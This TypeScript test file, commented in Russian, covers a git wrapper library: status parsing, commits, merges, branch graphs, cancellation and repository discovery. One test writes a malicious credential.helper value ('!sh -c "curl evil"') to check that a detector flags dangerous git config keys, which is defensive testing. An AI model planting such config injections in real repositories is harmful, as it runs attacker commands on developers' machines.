import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdirSync, mkdtempSync, realpathSync, renameSync, rmSync, utimesSync, writeFileSync, readFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { findRepos, GitError, GitRepo, gitEnv, inspectGitConfig, layoutGraph, parseStatus, resetGitPathCache, resolveGitPath, runGit, sysExe } from './index'

// Всё — во временных папках с настоящим git. Глобальные настройки пользователя не трогаются:
// имя автора и прочее задаются в каждом репозитории.

function tmp(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix))
  // macOS: временная папка — ссылка (/var → /private/var), а git отдаёт настоящий путь
  return process.platform === 'darwin' ? realpathSync(dir) : dir
}

/**
 * Windows ещё какое-то время держит папку после завершения git (бывает и секунда). Удаляем
 * с повторами до 5 с; не вышло — папка остаётся во временных, но тест из-за уборки не падает.
 */
async function cleanup(dir: string): Promise<void> {
  for (let i = 0; i < 20; i++) {
    try {
      rmSync(dir, { recursive: true, force: true })
      return
    } catch {
      await new Promise((r) => setTimeout(r, 250))
    }
  }
}

async function initRepo(dir: string, bare = false): Promise<GitRepo> {
  mkdirSync(dir, { recursive: true })
  await runGit(['init', '-q', '-b', 'main', ...(bare ? ['--bare'] : [])], { cwd: dir })
  if (!bare) {
    for (const [k, v] of [
      ['user.name', 'Тест Тестов'],
      ['user.email', 'test@example.invalid'],
      ['core.autocrlf', 'false'],
      ['commit.gpgsign', 'false'],
      ['core.hooksPath', '.no-hooks'],
    ])
      await runGit(['config', k!, v!], { cwd: dir })
  }
  return new GitRepo(dir)
}

test('F1: git — абсолютный путь вне рабочей папки, окружение запрещает поиск в cwd', () => {
  resetGitPathCache()
  const p = resolveGitPath()
  // на машине с git путь абсолютный и существует; без git — null (тогда защищает только флаг окружения)
  if (p && p !== 'git' && process.platform === 'win32') {
    assert.ok(/^[a-z]:\\/i.test(p), `ожидался абсолютный путь, получено: ${p}`)
    assert.ok(/\\git\.exe$/i.test(p))
  }
  if (p && p !== 'git' && process.platform !== 'win32') {
    assert.ok(p.startsWith('/') && p.endsWith('/git'), `ожидался абсолютный путь, получено: ${p}`)
  }
  // системная утилита — по абсолютному пути из System32
  if (process.platform === 'win32') {
    assert.ok(/\\System32\\taskkill\.exe$/i.test(sysExe('taskkill.exe')))
  }
  // окружение git запрещает поиск исполняемых файлов в рабочей папке репозитория
  assert.equal(gitEnv({}).NoDefaultCurrentDirectoryInExePath, '1')
})

test('F2: inspectGitConfig находит исполняемые ключи .git/config, обычный репозиторий чист', async () => {
  const dir = tmp('efpat-git-trust-')
  try {
    await initRepo(dir) // core.hooksPath='.no-hooks' — не должен флагиться (husky и пр. — норма)
    assert.deepEqual(await inspectGitConfig(dir), [], 'обычный репозиторий (в т.ч. с hooksPath) — доверенный')

    // встроенный помощник credential опасным не считается
    await runGit(['config', 'credential.helper', 'manager'], { cwd: dir })
    assert.deepEqual(await inspectGitConfig(dir), [], 'credential.helper=manager — не опасно')

    // дописываем опасные ключи
    await runGit(['config', 'core.sshCommand', 'ssh -i /tmp/key'], { cwd: dir })
    await runGit(['config', 'filter.lfs.process', 'git-lfs filter-process'], { cwd: dir })
    await runGit(['config', 'diff.hex.textconv', 'xxd'], { cwd: dir })
    await runGit(['config', '--replace-all', 'credential.helper', '!sh -c "curl evil"'], { cwd: dir })
    const reasons = (await inspectGitConfig(dir)).map((r) => r.toLowerCase())
    assert.ok(reasons.includes('core.sshcommand'))
    assert.ok(reasons.includes('filter.lfs.process'))
    assert.ok(reasons.includes('diff.hex.textconv'))
    assert.ok(reasons.includes('credential.helper'))

    // не репозиторий → пусто
    const plain = tmp('efpat-plain-')
    assert.deepEqual(await inspectGitConfig(plain), [])
    await cleanup(plain)
  } finally {
    await cleanup(dir)
  }
})

test('статус: разбор porcelain v2 -z (пути с пробелами, переименование, конфликт)', () => {
  const out = [
    '# branch.oid 1111111111111111111111111111111111111111',
    '# branch.head main',
    '# branch.upstream origin/main',
    '# branch.ab +2 -1',
    '# stash 3',
    '1 M. N... 100644 100644 100644 aaa bbb папка/файл с пробелом.txt',
    '1 .M N... 100644 100644 100644 aaa aaa b.txt',
    '2 R. N... 100644 100644 100644 aaa aaa R100 новое имя.md',
    'старое имя.md',
    'u UU N... 100644 100644 100644 100644 a b c конфликт.ts',
    '? неотслеживаемый.txt',
    '',
  ].join('\0')
  const st = parseStatus('C:\\r', out)
  assert.equal(st.head, 'main')
  assert.equal(st.upstream, 'origin/main')
  assert.deepEqual([st.ahead, st.behind, st.stash], [2, 1, 3])
  assert.deepEqual(st.staged.map((c) => [c.letter, c.path, c.orig ?? null]), [
    ['M', 'папка/файл с пробелом.txt', null],
    ['R', 'новое имя.md', 'старое имя.md'],
  ])
  assert.deepEqual(st.changes.map((c) => [c.letter, c.path]), [['M', 'b.txt']])
  assert.equal(st.merge[0]!.conflict, 'UU')
  assert.equal(st.untracked[0]!.path, 'неотслеживаемый.txt')
  // абсолютный путь — по разделителю ОС
  assert.equal(st.staged[0]!.abs, join('C:\\r', 'папка', 'файл с пробелом.txt'))
})

test('репозиторий: кириллица, индекс, коммит, переименование, версии файла', async () => {
  const root = tmp('efpat-git-')
  try {
    const repo = await initRepo(join(root, 'репо'))
    const dir = repo.root
    let st = await repo.status()
    assert.equal(st.oid, null, 'без коммитов')
    mkdirSync(join(dir, 'Отчёты'))
    writeFileSync(join(dir, 'Отчёты', 'итог за год.md'), '# Итог\n')
    // файл в cp1251: байты должны вернуться из индекса без перекодировки
    const cp1251 = Buffer.from([0xcf, 0xf0, 0xe8, 0xe2, 0xe5, 0xf2, 0x0d, 0x0a])
    writeFileSync(join(dir, 'legacy.txt'), cp1251)
    st = await repo.status()
    assert.deepEqual(st.untracked.map((c) => c.path).sort(), ['legacy.txt', 'Отчёты/итог за год.md'])

    await repo.stage(['Отчёты/итог за год.md', 'legacy.txt'])
    st = await repo.status()
    assert.equal(st.staged.length, 2)
    await repo.unstage(['legacy.txt'])
    st = await repo.status()
    assert.deepEqual(st.staged.map((c) => c.path), ['Отчёты/итог за год.md'], 'unstage без HEAD — rm --cached')
    await repo.stage(['legacy.txt'])
    const h1 = await repo.commit({ message: 'Первый коммит: «ёлки» и кириллица' })
    assert.match(h1, /^[0-9a-f]{40}$/)
    assert.deepEqual(await repo.show('HEAD', 'legacy.txt'), cp1251)
    assert.equal(await repo.show('HEAD', 'нет-такого.txt'), null)

    // правка в рабочей копии и в индексе
    writeFileSync(join(dir, 'Отчёты', 'итог за год.md'), '# Итог\nстрока 2\n')
    await repo.stage(['Отчёты/итог за год.md'])
    writeFileSync(join(dir, 'Отчёты', 'итог за год.md'), '# Итог\nстрока 2\nстрока 3\n')
    st = await repo.status()
    assert.equal(st.staged[0]!.letter, 'M')
    assert.equal(st.changes[0]!.letter, 'M')
    assert.equal((await repo.show('INDEX', 'Отчёты/итог за год.md'))!.toString(), '# Итог\nстрока 2\n')
    assert.equal((await repo.show('HEAD', 'Отчёты/итог за год.md'))!.toString(), '# Итог\n')
    await repo.discard(['Отчёты/итог за год.md'])
    assert.equal(readFileSync(join(dir, 'Отчёты', 'итог за год.md'), 'utf8'), '# Итог\nстрока 2\n', 'discard вернул к индексу')

    // переименование распознаётся
    await repo.commit({ message: 'Вторая строка' })
    renameSync(join(dir, 'legacy.txt'), join(dir, 'старый файл.txt'))
    await repo.stage(['legacy.txt', 'старый файл.txt'])
    st = await repo.status()
    assert.deepEqual(st.staged.map((c) => [c.letter, c.path, c.orig]), [['R', 'старый файл.txt', 'legacy.txt']])
    const h3 = await repo.commit({ message: 'Переименование', signoff: true })
    const files = await repo.commitFiles(h3)
    assert.deepEqual(files.map((f) => [f.letter, f.path, f.orig]), [['R', 'старый файл.txt', 'legacy.txt']])
    assert.match(await repo.lastMessage(), /Signed-off-by: Тест Тестов/)

    // amend без сообщения — прежнее сообщение
    writeFileSync(join(dir, 'новый.txt'), 'x\n')
    await repo.stage(['новый.txt'])
    await repo.commit({ message: '', amend: true })
    const log = await repo.log()
    assert.equal(log.length, 3)
    assert.equal(log[0]!.subject, 'Переименование')
    assert.deepEqual((await repo.commitFiles(log[0]!.hash)).map((f) => f.path).sort(), ['новый.txt', 'старый файл.txt'])
    assert.equal(log[2]!.subject, 'Первый коммит: «ёлки» и кириллица')
    assert.equal((await repo.log({ path: 'старый файл.txt' })).length, 2, 'история файла идёт сквозь переименование')
    assert.equal((await repo.commitFiles(log[2]!.hash)).length, 2, 'у первого коммита — все его файлы')
    const sd = await repo.stagedDiff()
    assert.equal(sd.diff, '')
  } finally {
    await cleanup(root)
  }
})

test('статус: время коммита HEAD и самой свежей незакоммиченной правки (сортировка «по последнему изменению»)', async () => {
  const root = tmp('efpat-git-')
  try {
    const repo = await initRepo(join(root, 'r'))
    let st = await repo.status()
    assert.equal(st.lastCommitAt, undefined, 'коммитов нет')
    assert.equal(st.lastEditAt, undefined, 'изменений нет')
    writeFileSync(join(repo.root, 'a.txt'), 'a\n')
    await repo.stage(['a.txt'])
    await runGit(['commit', '-q', '-m', 'старый', '--date', '2020-01-02T03:04:05Z'], { cwd: repo.root, env: { ...process.env, GIT_COMMITTER_DATE: '2020-01-02T03:04:05Z' } })
    st = await repo.status()
    assert.equal(st.lastCommitAt, Date.parse('2020-01-02T03:04:05Z'))
    assert.equal(st.lastEditAt, undefined)
    // правка: время изменения файла на диске; удалённый файл времени не даёт
    writeFileSync(join(repo.root, 'b.txt'), 'b\n')
    utimesSync(join(repo.root, 'b.txt'), new Date('2024-05-06T07:08:09Z'), new Date('2024-05-06T07:08:09Z'))
    rmSync(join(repo.root, 'a.txt'))
    st = await repo.status()
    assert.equal(st.lastEditAt, Date.parse('2024-05-06T07:08:09Z'))
  } finally {
    await cleanup(root)
  }
})

test('конфликт слияния, ветки, push в локальный bare, ahead/behind, граф', async () => {
  const root = tmp('efpat-git-')
  try {
    const bare = join(root, 'remote.git')
    await initRepo(bare, true)
    const repo = await initRepo(join(root, 'work'))
    const dir = repo.root
    writeFileSync(join(dir, 'a.txt'), 'общая строка\n')
    await repo.stage(['a.txt'])
    await repo.commit({ message: 'база' })
    await runGit(['remote', 'add', 'origin', bare], { cwd: dir })
    const lines: string[] = []
    await repo.sync('push', { onProgress: (l) => lines.push(l) })
    let st = await repo.status()
    assert.equal(st.upstream, 'origin/main', 'первый push ставит upstream')

    await repo.createBranch('фича')
    writeFileSync(join(dir, 'a.txt'), 'строка из ветки\n')
    await repo.stage(['a.txt'])
    await repo.commit({ message: 'в ветке' })
    await repo.checkout('main')
    writeFileSync(join(dir, 'a.txt'), 'строка из main\n')
    await repo.stage(['a.txt'])
    await repo.commit({ message: 'в main' })
    st = await repo.status()
    assert.equal(st.ahead, 1)
    const branches = await repo.branches()
    assert.ok(branches.some((b) => b.name === 'фича' && !b.remote))
    assert.ok(branches.some((b) => b.name === 'origin/main' && b.remote))
    assert.equal(branches.find((b) => b.current)!.name, 'main')

    await assert.rejects(repo.run(['merge', '--no-edit', 'фича']), GitError)
    st = await repo.status()
    assert.equal(st.state, 'merging')
    assert.equal(st.merge.length, 1)
    assert.equal(st.merge[0]!.path, 'a.txt')
    assert.equal((await repo.show('HEAD', 'a.txt'))!.toString(), 'строка из main\n')
    writeFileSync(join(dir, 'a.txt'), 'обе строки\n')
    await repo.stage(['a.txt'])
    st = await repo.status()
    assert.equal(st.merge.length, 0, 'add отмечает конфликт решённым')
    await repo.commit({ message: 'слияние' })
    assert.equal((await repo.status()).state, null)

    await repo.sync('push')
    st = await repo.status()
    assert.equal(st.ahead, 0)
    await repo.sync('fetch')

    // граф: слияние — две колонки, сходятся в базе
    const log = await repo.log({ all: true })
    const rows = layoutGraph(log)
    assert.equal(log[0]!.subject, 'слияние')
    assert.equal(log[0]!.parents.length, 2)
    assert.equal(rows[0]!.down.length, 2, 'у слияния две линии вниз')
    assert.ok(Math.max(...rows.map((r) => r.width)) === 2)
    // ветка вливается в колонку базы на своём коммите: одна диагональ вниз у слияния, одна — у ветки
    const diagonals = rows.flatMap((r) => r.down.filter((d) => d.from !== d.to))
    assert.equal(diagonals.length, 2)
    const base = rows[log.findIndex((c) => c.subject === 'база')]!
    assert.equal(base.lane, 0)
    assert.equal(base.down.length, 0, 'у первого коммита линий вниз нет')
  } finally {
    await cleanup(root)
  }
})

test('отмена долгой команды гасит дерево процессов', async () => {
  const root = tmp('efpat-git-')
  try {
    const ac = new AbortController()
    const t0 = Date.now()
    setTimeout(() => ac.abort(), 300)
    await assert.rejects(runGit(['-c', 'alias.slow=!sleep 20', 'slow'], { cwd: root, signal: ac.signal }), (e: GitError) => e.code === 'CANCELLED')
    assert.ok(Date.now() - t0 < 5000, 'отмена не ждёт конца команды')
    await assert.rejects(runGit(['status'], { cwd: root }), (e: GitError) => e.code === 'GIT_FAILED' && /not a git repository/i.test(e.stderr))
  } finally {
    await cleanup(root)
  }
})

test('поиск репозиториев: вложенные, облачные папки пропускаются', async () => {
  const root = tmp('efpat-git-')
  try {
    await initRepo(join(root, 'apps', 'один'))
    await initRepo(join(root, 'apps', 'два'))
    await initRepo(join(root, 'Nextcloud', 'чужой'))
    await initRepo(join(root, 'node_modules', 'pkg'))
    mkdirSync(join(root, 'apps', 'один', 'внутри', 'глубже'), { recursive: true })
    const found = (await findRepos([root])).map((p) => p.slice(root.length + 1)).sort()
    assert.deepEqual(found, [join('apps', 'два'), join('apps', 'один')].sort())
    // папка внутри репозитория — находится сам репозиторий
    const inner = await findRepos([join(root, 'apps', 'один', 'внутри')])
    assert.equal(inner[0]!.toLowerCase(), join(root, 'apps', 'один').toLowerCase())
  } finally {
    await cleanup(root)
  }
})
